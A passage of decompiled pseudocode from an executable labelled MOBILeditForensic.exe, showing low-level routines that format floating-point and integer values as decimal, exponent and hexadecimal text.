  ulonglong local_58;
  
  local_58 = DAT_143526600 ^ (ulonglong)auStackY_118;
  if (param_4 == 0.0) {
    if (param_2 == param_3) {
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = 0x30;
    *param_1 = param_2 + 1;
    *(undefined4 *)(param_1 + 1) = 0;
    return param_1;
  }
  if (param_5 < 0) {
    param_5 = 6;
LAB_140422a7a:
    pfVar10 = (float *)(&DAT_142f9a0a0 + (longlong)(((param_5 + 10) * (param_5 + -1)) / 2) * 4);
    iVar4 = param_5;
  }
  else {
    if (param_5 == 0) {
      param_5 = 1;
      goto LAB_140422a7a;
    }
    if ((param_5 < 1000000) && (param_5 < 8)) goto LAB_140422a7a;
    pfVar10 = (float *)&DAT_142f9a1a0;
    iVar4 = 1000000;
    if (param_5 < 1000000) {
      iVar4 = param_5;
    }
    iVar3 = 1000000;
    if (param_5 < 1000000) {
      iVar3 = param_5;
    }
    param_5 = iVar3;
    if (0x27 < param_5) {
      iVar4 = 0x27;
    }
  }
  for (pfVar6 = pfVar10;
      (pfVar6 != pfVar10 + (longlong)iVar4 + 5 && ((uint)*pfVar6 < (uint)param_4));
      pfVar6 = pfVar6 + 1) {
  }
  iVar4 = (int)((longlong)pfVar6 - (longlong)pfVar10 >> 2) + -5;
  if ((iVar4 < param_5) && (-5 < iVar4)) {
    bVar2 = true;
    uVar9 = (param_5 - iVar4) - 1;
    if (0x25 < (int)uVar9) {
      uVar9 = 0x25;
    }
    if ((int)uVar9 < 0) {
      uVar5 = 6;
    }
    else {
      uVar5 = uVar9;
      if (999999999 < (int)uVar9) {
        pauVar7 = (undefined1 (*) [32])local_63;
        pauVar11 = (undefined1 (*) [32])0x0;
        _Src = (undefined1 (*) [32])0x0;
        goto LAB_140422c02;
      }
    }
    FUN_14042e500(&local_e8,local_d8,local_63,(ulonglong)(double)param_4,uVar5);
    pauVar11 = (undefined1 (*) [32])0x0;
    pauVar7 = (undefined1 (*) [32])*extraout_RAX;
    _Src = (undefined1 (*) [32])0x0;
  }
  else {
    bVar2 = false;
    uVar9 = param_5 - 1;
    if (0x6f < (int)uVar9) {
      uVar9 = 0x6f;
    }
    if ((int)uVar9 < 0) {
      uVar5 = 6;
LAB_140422ba2:
      FUN_14043f020(&local_e8,local_d8,local_63,(ulonglong)(double)param_4,uVar5);
    }
    else {
      uVar5 = uVar9;
      if ((int)uVar9 < 1000000000) goto LAB_140422ba2;
      local_e8 = (undefined1 (*) [32])local_63;
      uStack_e0 = 0x84;
    }
    pauVar11 = local_e8;
    pauVar7 = thunk_FUN_140e20440((undefined1 (*) [32])local_d8,local_e8,0x65);
    _Src = pauVar7;
  }
LAB_140422c02:
  if (0 < (int)uVar9) {
    cVar1 = pauVar7[-1][0x1f];
    while (cVar1 == '0') {
      cVar1 = pauVar7[-1][0x1e];
      pauVar7 = (undefined1 (*) [32])(pauVar7[-1] + 0x1f);
    }
    if (pauVar7[-1][0x1f] == '.') {
      pauVar7 = (undefined1 (*) [32])(pauVar7[-1] + 0x1f);
    }
  }
  sVar8 = (longlong)pauVar7 - (longlong)local_d8;
  if ((longlong)param_3 - (longlong)param_2 < (longlong)sVar8) {
LAB_140422c3c:
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(param_2,local_d8,sVar8);
    _Dst = param_2 + sVar8;
    if (!bVar2) {
      sVar8 = (longlong)pauVar11 - (longlong)_Src;
      if ((longlong)param_3 - (longlong)_Dst < (longlong)sVar8) goto LAB_140422c3c;
      memcpy(_Dst,_Src,sVar8);
      _Dst = _Dst + sVar8;
    }
    *param_1 = _Dst;
    *(undefined4 *)(param_1 + 1) = 0;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140422cd0 | MOBILeditForensic.exe.c:680036] */
undefined8 *
FUN_140422cd0(undefined8 *param_1,undefined1 *param_2,undefined1 *param_3,ulonglong param_4,
             int param_5)

{
  char cVar1;
  bool bVar2;
  ulonglong uVar3;
  int iVar4;
  uint uVar5;
  undefined8 *extraout_RAX;
  undefined1 (*pauVar6) [32];
  int iVar7;
  ulonglong *puVar8;
  size_t sVar9;
  uint uVar10;
  undefined1 *_Dst;
  ulonglong uVar11;
  ulonglong *puVar12;
  undefined1 (*_Src) [32];
  undefined1 (*pauVar13) [32];
  undefined1 auStackY_3a8 [32];
  undefined1 (*local_378) [32];
  undefined4 uStack_370;
  char local_368 [773];
  char local_63 [11];
  ulonglong local_58;
  
  local_58 = DAT_143526600 ^ (ulonglong)auStackY_3a8;
  if (param_4 == 0) {
    if (param_2 == param_3) {
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    *param_2 = 0x30;
    *param_1 = param_2 + 1;
    *(undefined4 *)(param_1 + 1) = 0;
    return param_1;
  }
  if (param_5 < 0) {
    param_5 = 6;
LAB_140422d6a:
    puVar12 = (ulonglong *)(&DAT_142f9a250 + (longlong)(((param_5 + 10) * (param_5 + -1)) / 2) * 8);
    iVar7 = param_5;
  }
  else {
    if (param_5 == 0) {
      param_5 = 1;
      goto LAB_140422d6a;
    }
    if ((param_5 < 1000000) && (param_5 < 0x10)) goto LAB_140422d6a;
    puVar12 = (ulonglong *)&DAT_142f9a870;
    iVar7 = 1000000;
    if (param_5 < 1000000) {
      iVar7 = param_5;
    }
    iVar4 = 1000000;
    if (param_5 < 1000000) {
      iVar4 = param_5;
    }
    param_5 = iVar4;
    if (0x135 < param_5) {
      iVar7 = 0x135;
    }
  }
  puVar8 = puVar12;
  if (param_5 < 0x9c) {
    for (; (puVar8 != puVar12 + (longlong)iVar7 + 5 && (*puVar8 < param_4)); puVar8 = puVar8 + 1) {
    }
  }
  else {
    uVar11 = (longlong)(puVar12 + (longlong)iVar7 + 5) - (longlong)puVar12 >> 3;
    while (uVar3 = uVar11, 0 < (longlong)uVar3) {
      uVar11 = uVar3 >> 1;
      if (puVar8[uVar11] < param_4) {
        puVar8 = puVar8 + uVar11 + 1;
        uVar11 = uVar3 + (-1 - uVar11);
      }
    }
  }
  iVar7 = (int)((longlong)puVar8 - (longlong)puVar12 >> 3) + -5;
  if ((iVar7 < param_5) && (-5 < iVar7)) {
    bVar2 = true;
    uVar10 = (param_5 - iVar7) - 1;
    if (0x42 < (int)uVar10) {
      uVar10 = 0x42;
    }
    if ((int)uVar10 < 0) {
      uVar5 = 6;
    }
    else {
      uVar5 = uVar10;
      if (999999999 < (int)uVar10) {
        pauVar6 = (undefined1 (*) [32])local_63;
        pauVar13 = (undefined1 (*) [32])0x0;
        _Src = (undefined1 (*) [32])0x0;
        goto LAB_140422f3b;
      }
    }
    FUN_14042e500(&local_378,local_368,local_63,param_4,uVar5);
    pauVar13 = (undefined1 (*) [32])0x0;
    pauVar6 = (undefined1 (*) [32])*extraout_RAX;
    _Src = (undefined1 (*) [32])0x0;
  }
  else {
    bVar2 = false;
    uVar10 = param_5 - 1;
    if (0x2fe < (int)uVar10) {
      uVar10 = 0x2fe;
    }
    if ((int)uVar10 < 0) {
      uVar5 = 6;
LAB_140422edf:
      FUN_14043f020(&local_378,local_368,local_63,param_4,uVar5);
    }
    else {
      uVar5 = uVar10;
      if ((int)uVar10 < 1000000000) goto LAB_140422edf;
      local_378 = (undefined1 (*) [32])local_63;
      uStack_370 = 0x84;
    }
    pauVar13 = local_378;
    pauVar6 = thunk_FUN_140e20440((undefined1 (*) [32])local_368,local_378,0x65);
    _Src = pauVar6;
  }
LAB_140422f3b:
  if (0 < (int)uVar10) {
    cVar1 = pauVar6[-1][0x1f];
    while (cVar1 == '0') {
      cVar1 = pauVar6[-1][0x1e];
      pauVar6 = (undefined1 (*) [32])(pauVar6[-1] + 0x1f);
    }
    if (pauVar6[-1][0x1f] == '.') {
      pauVar6 = (undefined1 (*) [32])(pauVar6[-1] + 0x1f);
    }
  }
  sVar9 = (longlong)pauVar6 - (longlong)local_368;
  if ((longlong)param_3 - (longlong)param_2 < (longlong)sVar9) {
LAB_140422f78:
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    memcpy(param_2,local_368,sVar9);
    _Dst = param_2 + sVar9;
    if (!bVar2) {
      sVar9 = (longlong)pauVar13 - (longlong)_Src;
      if ((longlong)param_3 - (longlong)_Dst < (longlong)sVar9) goto LAB_140422f78;
      memcpy(_Dst,_Src,sVar9);
      _Dst = _Dst + sVar9;
    }
    *param_1 = _Dst;
    *(undefined4 *)(param_1 + 1) = 0;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140423010 | MOBILeditForensic.exe.c:680198] */
undefined8 * FUN_140423010(undefined8 *param_1,char *param_2,char *param_3,uint param_4,int param_5)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  longlong lVar4;
  size_t _Size;
  char *pcVar5;
  int iVar6;
  uint uVar7;
  char *_Src;
  char cVar8;
  undefined1 auStack_68 [63];
  char local_29;
  undefined8 local_28;
  
  local_28 = DAT_143526600 ^ (ulonglong)auStack_68;
  iVar6 = 6;
  if (-1 < param_5) {
    iVar6 = param_5;
  }
  uVar3 = param_4 >> 0x17;
  uVar7 = (param_4 & 0x7fffff) * 2;
  if (uVar3 == 0) {
    uVar1 = -(uint)((param_4 & 0x7fffff) != 0) & 0xffffff82;
  }
  else {
    uVar1 = uVar3 - 0x7f;
  }
  if (uVar3 != 0) {
    uVar7 = uVar7 | 0x1000000;
  }
  uVar3 = -uVar1;
  if ((int)-uVar1 < 0) {
    uVar3 = uVar1;
  }
  cVar8 = '-';
  if (-1 < (int)uVar1) {
    cVar8 = '+';
  }
  if (uVar3 < 10) {
    lVar4 = 4;
  }
  else {
    lVar4 = 6 - (ulonglong)(uVar3 < 100);
  }
  if (((longlong)param_3 - (longlong)param_2 < (longlong)iVar6) ||
     (((longlong)param_3 - (longlong)param_2) - (longlong)iVar6 <
      (longlong)((ulonglong)(0 < iVar6) + lVar4))) {
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    if (iVar6 < 6) {
      uVar7 = uVar7 + (1 << (('\x06' - (char)iVar6) * '\x04' & 0x1fU) & (uVar7 * 2 - 1 | uVar7) &
                      uVar7 * 2);
    }
    uVar1 = uVar7 & 0xffffff;
    *param_2 = (char)(uVar7 >> 0x18) + '0';
    pcVar5 = param_2 + 1;
    if (0 < iVar6) {
      *pcVar5 = '.';
      iVar6 = iVar6 + -1;
      iVar2 = 0x14;
      param_2[2] = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 >> 0x14];
      pcVar5 = param_2 + 3;
      if (iVar6 != 0) {
        uVar7 = 0x100000;
        do {
          if (iVar2 == 0) {
            memset(pcVar5,0x30,(longlong)iVar6);
            pcVar5 = pcVar5 + iVar6;
            break;
          }
          iVar2 = iVar2 + -4;
          uVar1 = uVar1 & uVar7 - 1;
          uVar7 = uVar7 >> 4 | uVar7 << 0x1c;
          *pcVar5 = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 >> ((byte)iVar2 & 0x3f)];
          pcVar5 = pcVar5 + 1;
          iVar6 = iVar6 + -1;
        } while (iVar6 != 0);
      }
    }
    *pcVar5 = 'p';
    _Src = (char *)&local_28;
    pcVar5[1] = cVar8;
    pcVar5 = pcVar5 + 2;
    do {
      _Src = _Src + -1;
      *_Src = (char)uVar3 + (char)((ulonglong)uVar3 / 10) * -10 + '0';
      uVar3 = (uint)((ulonglong)uVar3 / 10);
    } while (uVar3 != 0);
    _Size = (longlong)&local_28 - (longlong)_Src;
    if ((longlong)param_3 - (longlong)pcVar5 < (longlong)_Size) {
      *(undefined4 *)(param_1 + 1) = 0x84;
    }
    else {
      memcpy(pcVar5,_Src,_Size);
      *(undefined4 *)(param_1 + 1) = 0;
      param_3 = pcVar5 + _Size;
    }
    *param_1 = param_3;
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140423240 | MOBILeditForensic.exe.c:680309] */
undefined8 *
FUN_140423240(undefined8 *param_1,char *param_2,char *param_3,ulonglong param_4,int param_5)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  longlong lVar4;
  size_t _Size;
  char *pcVar5;
  int iVar6;
  ulonglong uVar7;
  ulonglong uVar8;
  char *_Src;
  char cVar9;
  undefined1 auStack_68 [63];
  char local_29;
  undefined8 local_28;
  
  local_28 = DAT_143526600 ^ (ulonglong)auStack_68;
  iVar6 = 0xd;
  if (-1 < param_5) {
    iVar6 = param_5;
  }
  uVar7 = param_4 & 0xfffffffffffff;
  uVar1 = (uint)(param_4 >> 0x20);
  uVar3 = uVar1 >> 0x14;
  if (uVar3 == 0) {
    uVar1 = -(uint)(uVar7 != 0) & 0xfffffc02;
  }
  else {
    uVar1 = (uVar1 >> 0x14) - 0x3ff;
  }
  if (uVar3 != 0) {
    uVar7 = uVar7 | 0x10000000000000;
  }
  uVar3 = -uVar1;
  if ((int)-uVar1 < 0) {
    uVar3 = uVar1;
  }
  cVar9 = '-';
  if (-1 < (int)uVar1) {
    cVar9 = '+';
  }
  if (uVar3 < 10) {
    lVar4 = 4;
  }
  else if (uVar3 < 100) {
    lVar4 = 5;
  }
  else {
    lVar4 = 7 - (ulonglong)(uVar3 < 1000);
  }
  if (((longlong)iVar6 <= (longlong)param_3 - (longlong)param_2) &&
     ((longlong)((ulonglong)(0 < iVar6) + lVar4) <=
      ((longlong)param_3 - (longlong)param_2) - (longlong)iVar6)) {
    if (iVar6 < 0xd) {
      uVar7 = uVar7 + (1L << (('\r' - (char)iVar6) * '\x04' & 0x3fU) & (uVar7 * 2 - 1 | uVar7) &
                      uVar7 * 2);
    }
    uVar8 = uVar7 & 0xfffffffffffff;
    *param_2 = (char)(uVar7 >> 0x34) + '0';
    pcVar5 = param_2 + 1;
    if (0 < iVar6) {
      *pcVar5 = '.';
      iVar6 = iVar6 + -1;
      iVar2 = 0x30;
      param_2[2] = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar8 >> 0x30];
      pcVar5 = param_2 + 3;
      if (iVar6 != 0) {
        uVar7 = 0x1000000000000;
        do {
          if (iVar2 == 0) {
            memset(pcVar5,0x30,(longlong)iVar6);
            pcVar5 = pcVar5 + iVar6;
            break;
          }
          iVar2 = iVar2 + -4;
          uVar8 = uVar8 & uVar7 - 1;
          uVar7 = uVar7 >> 4 | uVar7 << 0x3c;
          *pcVar5 = "0123456789abcdefghijklmnopqrstuvwxyz"
                    [uVar8 >> ((byte)iVar2 & 0x3f) & 0xffffffff];
          pcVar5 = pcVar5 + 1;
          iVar6 = iVar6 + -1;
        } while (iVar6 != 0);
      }
    }
    *pcVar5 = 'p';
    _Src = (char *)&local_28;
    pcVar5[1] = cVar9;
    pcVar5 = pcVar5 + 2;
    do {
      _Src = _Src + -1;
      *_Src = (char)uVar3 + (char)((ulonglong)uVar3 / 10) * -10 + '0';
      uVar3 = (uint)((ulonglong)uVar3 / 10);
    } while (uVar3 != 0);
    _Size = (longlong)&local_28 - (longlong)_Src;
    if ((longlong)_Size <= (longlong)param_3 - (longlong)pcVar5) {
      memcpy(pcVar5,_Src,_Size);
      *(undefined4 *)(param_1 + 1) = 0;
      param_3 = pcVar5 + _Size;
      goto LAB_14042346f;
    }
  }
  *(undefined4 *)(param_1 + 1) = 0x84;
LAB_14042346f:
  *param_1 = param_3;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404234a0 | MOBILeditForensic.exe.c:680423] */
undefined8 * FUN_1404234a0(undefined8 *param_1,char *param_2,char *param_3,uint param_4)

{
  char *_Dst;
  char cVar1;
  byte bVar2;
  char *pcVar3;
  size_t _Size;
  uint uVar4;
  uint uVar5;
  undefined1 auStack_58 [63];
  char local_19;
  undefined8 local_18;
  
  local_18 = DAT_143526600 ^ (ulonglong)auStack_58;
  if (param_4 == 0) {
    if (3 < (longlong)param_3 - (longlong)param_2) {
      builtin_strncpy(param_2,"0p+0",4);
      *param_1 = param_2 + 4;
      *(undefined4 *)(param_1 + 1) = 0;
      return param_1;
    }
  }
  else {
    uVar5 = 0xffffff82;
    if (param_4 >> 0x17 != 0) {
      uVar5 = (param_4 >> 0x17) - 0x7f;
    }
    if (param_2 != param_3) {
      *param_2 = (param_4 >> 0x17 != 0) + '0';
      pcVar3 = param_2 + 1;
      if ((param_4 & 0x7fffff) != 0) {
        if (pcVar3 == param_3) goto LAB_1404234cc;
        *pcVar3 = '.';
        pcVar3 = param_2 + 2;
        bVar2 = 0x18;
        uVar4 = (param_4 & 0x7fffff) * 2;
        do {
          bVar2 = bVar2 - 4;
          if (pcVar3 == param_3) goto LAB_1404235f6;
          *pcVar3 = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar4 >> (bVar2 & 0x3f)];
          pcVar3 = pcVar3 + 1;
          uVar4 = uVar4 & (1 << (bVar2 & 0x1f)) - 1U;
        } while (uVar4 != 0);
      }
      if (1 < (longlong)param_3 - (longlong)pcVar3) {
        *pcVar3 = 'p';
        _Dst = pcVar3 + 2;
        cVar1 = '-';
        if (-1 < (int)uVar5) {
          cVar1 = '+';
        }
        pcVar3[1] = cVar1;
        uVar4 = -uVar5;
        if ((int)-uVar5 < 0) {
          uVar4 = uVar5;
        }
        pcVar3 = (char *)&local_18;
        do {
          pcVar3 = pcVar3 + -1;
          *pcVar3 = (char)uVar4 + (char)((ulonglong)uVar4 / 10) * -10 + '0';
          uVar4 = (uint)((ulonglong)uVar4 / 10);
        } while (uVar4 != 0);
        _Size = (longlong)&local_18 - (longlong)pcVar3;
        if ((longlong)param_3 - (longlong)_Dst < (longlong)_Size) {
          *(undefined4 *)(param_1 + 1) = 0x84;
        }
        else {
          memcpy(_Dst,pcVar3,_Size);
          param_3 = _Dst + _Size;
          *(undefined4 *)(param_1 + 1) = 0;
        }
        *param_1 = param_3;
        return param_1;
      }
LAB_1404235f6:
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
  }
LAB_1404234cc:
  *param_1 = param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140423640 | MOBILeditForensic.exe.c:680514] */
undefined8 * FUN_140423640(undefined8 *param_1,char *param_2,char *param_3,ulonglong param_4)

{
  char *_Dst;
  char cVar1;
  uint uVar2;
  byte bVar3;
  uint uVar4;
  char *pcVar5;
  size_t _Size;
  ulonglong uVar6;
  uint uVar7;
  undefined1 auStack_58 [63];
  char local_19;
  undefined8 local_18;
  
  local_18 = DAT_143526600 ^ (ulonglong)auStack_58;
  if (param_4 == 0) {
    if ((longlong)param_3 - (longlong)param_2 < 4) {
      *param_1 = param_3;
      *(undefined4 *)(param_1 + 1) = 0x84;
      return param_1;
    }
    builtin_strncpy(param_2,"0p+0",4);
    *param_1 = param_2 + 4;
    *(undefined4 *)(param_1 + 1) = 0;
    return param_1;
  }
  uVar6 = param_4 & 0xfffffffffffff;
  uVar7 = 0xfffffc02;
  uVar4 = (uint)(param_4 >> 0x20);
  uVar2 = uVar4 >> 0x14;
  if (uVar2 != 0) {
    uVar7 = (uVar4 >> 0x14) - 0x3ff;
  }
  if (param_2 != param_3) {
    *param_2 = (uVar2 != 0) + '0';
    pcVar5 = param_2 + 1;
    if (uVar6 != 0) {
      if (pcVar5 == param_3) goto LAB_1404236c0;
      *pcVar5 = '.';
      pcVar5 = param_2 + 2;
      bVar3 = 0x34;
      do {
        bVar3 = bVar3 - 4;
        if (pcVar5 == param_3) goto LAB_1404236c0;
        *pcVar5 = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar6 >> (bVar3 & 0x3f) & 0xffffffff];
        pcVar5 = pcVar5 + 1;
        uVar6 = uVar6 & (1L << (bVar3 & 0x3f)) - 1U;
      } while (uVar6 != 0);
    }
    if (1 < (longlong)param_3 - (longlong)pcVar5) {
      *pcVar5 = 'p';
      _Dst = pcVar5 + 2;
      cVar1 = '-';
      if (-1 < (int)uVar7) {
        cVar1 = '+';
      }
      pcVar5[1] = cVar1;
      uVar4 = -uVar7;
      if ((int)-uVar7 < 0) {
        uVar4 = uVar7;
      }
      pcVar5 = (char *)&local_18;
      do {
        pcVar5 = pcVar5 + -1;
        *pcVar5 = (char)uVar4 + (char)((ulonglong)uVar4 / 10) * -10 + '0';
        uVar4 = (uint)((ulonglong)uVar4 / 10);
      } while (uVar4 != 0);
      _Size = (longlong)&local_18 - (longlong)pcVar5;
      if ((longlong)param_3 - (longlong)_Dst < (longlong)_Size) {
        *(undefined4 *)(param_1 + 1) = 0x84;
      }
      else {
        memcpy(_Dst,pcVar5,_Size);
        param_3 = _Dst + _Size;
        *(undefined4 *)(param_1 + 1) = 0;
      }
      *param_1 = param_3;
      return param_1;
    }
  }
LAB_1404236c0:
  *param_1 = param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x1404237f0 | MOBILeditForensic.exe.c:680604] */
longlong * FUN_1404237f0(longlong *param_1,char *param_2,char *param_3,uint param_4,int param_5)

{
  ulonglong uVar1;
  uint uVar2;
  uint uVar3;
  char *local_28;
  undefined4 local_20;
  
  if (param_4 == 0) {
    if (param_5 == 1) {
      if (4 < (longlong)param_3 - (longlong)param_2) {
        param_3 = param_2 + 5;
        builtin_strncpy(param_2,"0e+00",5);
        local_20 = 0;
        goto LAB_1404238de;
      }
    }
    else if (param_2 != param_3) {
      *param_2 = '0';
      param_3 = param_2 + 1;
      local_20 = 0;
      goto LAB_1404238de;
    }
    local_20 = 0x84;
  }
  else {
    uVar2 = param_4 & 0x7fffff;
    uVar3 = param_4 >> 0x17;
    if ((param_5 == 2) && (0 < (int)(uVar3 - 0x96))) {
      FUN_140427de0((longlong *)&local_28,param_2,(longlong)param_3,uVar2 | 0x800000,uVar3 - 0x96);
      param_3 = local_28;
    }
    else {
      uVar1 = FUN_14043fb30(uVar2,uVar3);
      FUN_14042edb0((longlong *)&local_28,param_2,(longlong)param_3,uVar1,param_5,uVar2,uVar3);
      param_3 = local_28;
    }
  }
LAB_1404238de:
  *param_1 = (longlong)param_3;
  *(undefined4 *)(param_1 + 1) = local_20;
  return param_1;
}


/* [VA: 0x140423900 | MOBILeditForensic.exe.c:680651] */
longlong *
FUN_140423900(longlong *param_1,char *param_2,char *param_3,ulonglong param_4,int param_5)

{
  longlong lVar1;
  longlong *plVar2;
  longlong local_18 [2];
  
  plVar2 = FUN_14042eac0(local_18,param_2,param_3,param_4,param_5);
  lVar1 = *plVar2;
  *(int *)(param_1 + 1) = (int)plVar2[1];
  *param_1 = lVar1;
  return param_1;
}


/* [VA: 0x140423930 | MOBILeditForensic.exe.c:680668] */
undefined8 *
FUN_140423930(undefined8 *param_1,char *param_2,char *param_3,float param_4,uint param_5)

{
  if ((int)param_5 < 0) {
    FUN_14043f020(param_1,param_2,param_3,(ulonglong)(double)param_4,6);
    return param_1;
  }
  if ((int)param_5 < 1000000000) {
    FUN_14043f020(param_1,param_2,param_3,(ulonglong)(double)param_4,param_5);
    return param_1;
  }
  *param_1 = param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x140423990 | MOBILeditForensic.exe.c:680687] */
undefined8 *
FUN_140423990(undefined8 *param_1,char *param_2,char *param_3,ulonglong param_4,uint param_5)

{
  if ((int)param_5 < 0) {
    FUN_14043f020(param_1,param_2,param_3,param_4,6);
    return param_1;
  }
  if ((int)param_5 < 1000000000) {
    FUN_14043f020(param_1,param_2,param_3,param_4,param_5);
    return param_1;
  }
  *param_1 = param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x1404239f0 | MOBILeditForensic.exe.c:680706] */
undefined8 * FUN_1404239f0(undefined8 *param_1,undefined8 *param_2,undefined1 param_3)

{
  longlong lVar1;
  longlong lVar2;
  
  if ((ulonglong)param_2[3] < param_2[2] + 1) {
    (**(code **)*param_2)(param_2);
  }
  lVar1 = param_2[2];
  lVar2 = param_2[1];
  *param_1 = param_2;
  *(undefined1 *)(lVar2 + lVar1) = param_3;
  param_2[2] = param_2[2] + 1;
  return param_1;
}


/* [VA: 0x140423a50 | MOBILeditForensic.exe.c:680725] */
longlong *
FUN_140423a50(longlong *param_1,undefined8 *param_2,byte param_3,int *param_4,longlong param_5)

{
  byte local_38 [16];
  byte *local_28;
  undefined8 uStack_20;
  int local_18;
  
  local_38[0] = param_3;
  if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
    local_18 = param_4[4];
    local_28 = *(byte **)param_4;
    uStack_20 = *(undefined8 *)(param_4 + 2);
    FUN_14042c900(param_1,param_2,param_3,(int *)&local_28,param_5);
    return param_1;
  }
  local_28 = local_38;
  uStack_20 = 1;
  FUN_140423f80(param_1,param_2,(longlong *)&local_28,param_4);
  return param_1;
}


/* [VA: 0x140423ae0 | MOBILeditForensic.exe.c:680750] */
undefined8 * FUN_140423ae0(undefined8 *param_1,undefined8 *param_2,char *param_3)

{
  char cVar1;
  
  if (param_3 != (char *)0x0) {
    cVar1 = *param_3;
    while (cVar1 != '\0') {
      cVar1 = *param_3;
      param_3 = param_3 + 1;
      if ((ulonglong)param_2[3] < param_2[2] + 1) {
        (**(code **)*param_2)(param_2);
      }
      *(char *)(param_2[2] + param_2[1]) = cVar1;
      param_2[2] = param_2[2] + 1;
      cVar1 = *param_3;
    }
    *param_1 = param_2;
    return param_1;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("String pointer is null.");
}


/* [VA: 0x140423b70 | MOBILeditForensic.exe.c:680776] */
undefined8 * FUN_140423b70(undefined8 *param_1,undefined8 *param_2,longlong param_3,int *param_4)

{
  longlong local_18;
  longlong lStack_10;
  
  lStack_10 = -1;
  do {
    lStack_10 = lStack_10 + 1;
  } while (*(char *)(param_3 + lStack_10) != '\0');
  local_18 = param_3;
  FUN_140423f80(param_1,param_2,&local_18,param_4);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140423bc0 | MOBILeditForensic.exe.c:680795] */
undefined8 * FUN_140423bc0(undefined8 *param_1,undefined8 *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  uint uVar2;
  ulonglong *_Src;
  longlong lVar3;
  undefined1 *puVar4;
  size_t _Size;
  undefined1 *puVar5;
  undefined8 uStack_b0;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  _Src = local_28;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = (uint)param_3;
    param_3 = param_3 >> 4;
    *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar2 & 0xf];
  } while (param_3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    uStack_b0 = 0x140423c3d;
    memcpy(local_88,_Src,_Size);
    puVar4 = local_88 + _Size;
  }
  else {
    puVar4 = local_70;
  }
  if ((ulonglong)param_2[3] < param_2[2] + 1) {
    uStack_b0 = 0x140423c5a;
    (**(code **)*param_2)(param_2);
  }
  *(undefined1 *)(param_2[2] + param_2[1]) = 0x30;
  param_2[2] = param_2[2] + 1;
  if ((ulonglong)param_2[3] < param_2[2] + 1) {
    uStack_b0 = 0x140423c7f;
    (**(code **)*param_2)(param_2);
  }
  *(undefined1 *)(param_2[2] + param_2[1]) = 0x78;
  lVar3 = param_2[2] + 1;
  param_2[2] = lVar3;
  for (puVar5 = local_88; puVar5 != puVar4; puVar5 = puVar5 + 1) {
    uVar1 = *puVar5;
    if ((ulonglong)param_2[3] < lVar3 + 1U) {
      uStack_b0 = 0x140423cc4;
      (**(code **)*param_2)(param_2);
    }
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
    lVar3 = param_2[2];
  }
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140423d20 | MOBILeditForensic.exe.c:680860] */
longlong * FUN_140423d20(longlong *param_1,undefined8 *param_2,ulonglong param_3,int *param_4)

{
  uint uVar1;
  char *pcVar2;
  ulonglong *_Src;
  size_t _Size;
  undefined1 auStackY_f8 [32];
  undefined1 local_c8 [4];
  undefined2 local_c4 [2];
  int local_c0 [2];
  char *local_b8;
  undefined8 uStack_b0;
  undefined2 *local_a8;
  undefined1 *local_a0;
  int *local_98;
  int *local_90;
  char *local_88;
  char **local_80;
  char local_78 [16];
  char local_68 [63];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStackY_f8;
  _Src = local_28;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar1 = (uint)param_3;
    param_3 = param_3 >> 4;
    *(char *)_Src = "0123456789abcdefghijklmnopqrstuvwxyz"[uVar1 & 0xf];
  } while (param_3 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x11) {
    memcpy(local_78,_Src,_Size);
    uStack_b0 = (ulonglong)uStack_b0._4_4_ << 0x20;
    local_b8 = local_78 + _Size;
  }
  else {
    local_b8 = local_68;
    uStack_b0 = CONCAT44(uStack_b0._4_4_,0x84);
  }
  local_c0[0] = ((int)local_b8 - (int)local_78) + 2;
  local_c4[0] = 0x7830;
  if ((char)param_4[2] == 'P') {
    local_c4[0] = 0x5830;
    for (pcVar2 = local_78; pcVar2 != local_b8; pcVar2 = pcVar2 + 1) {
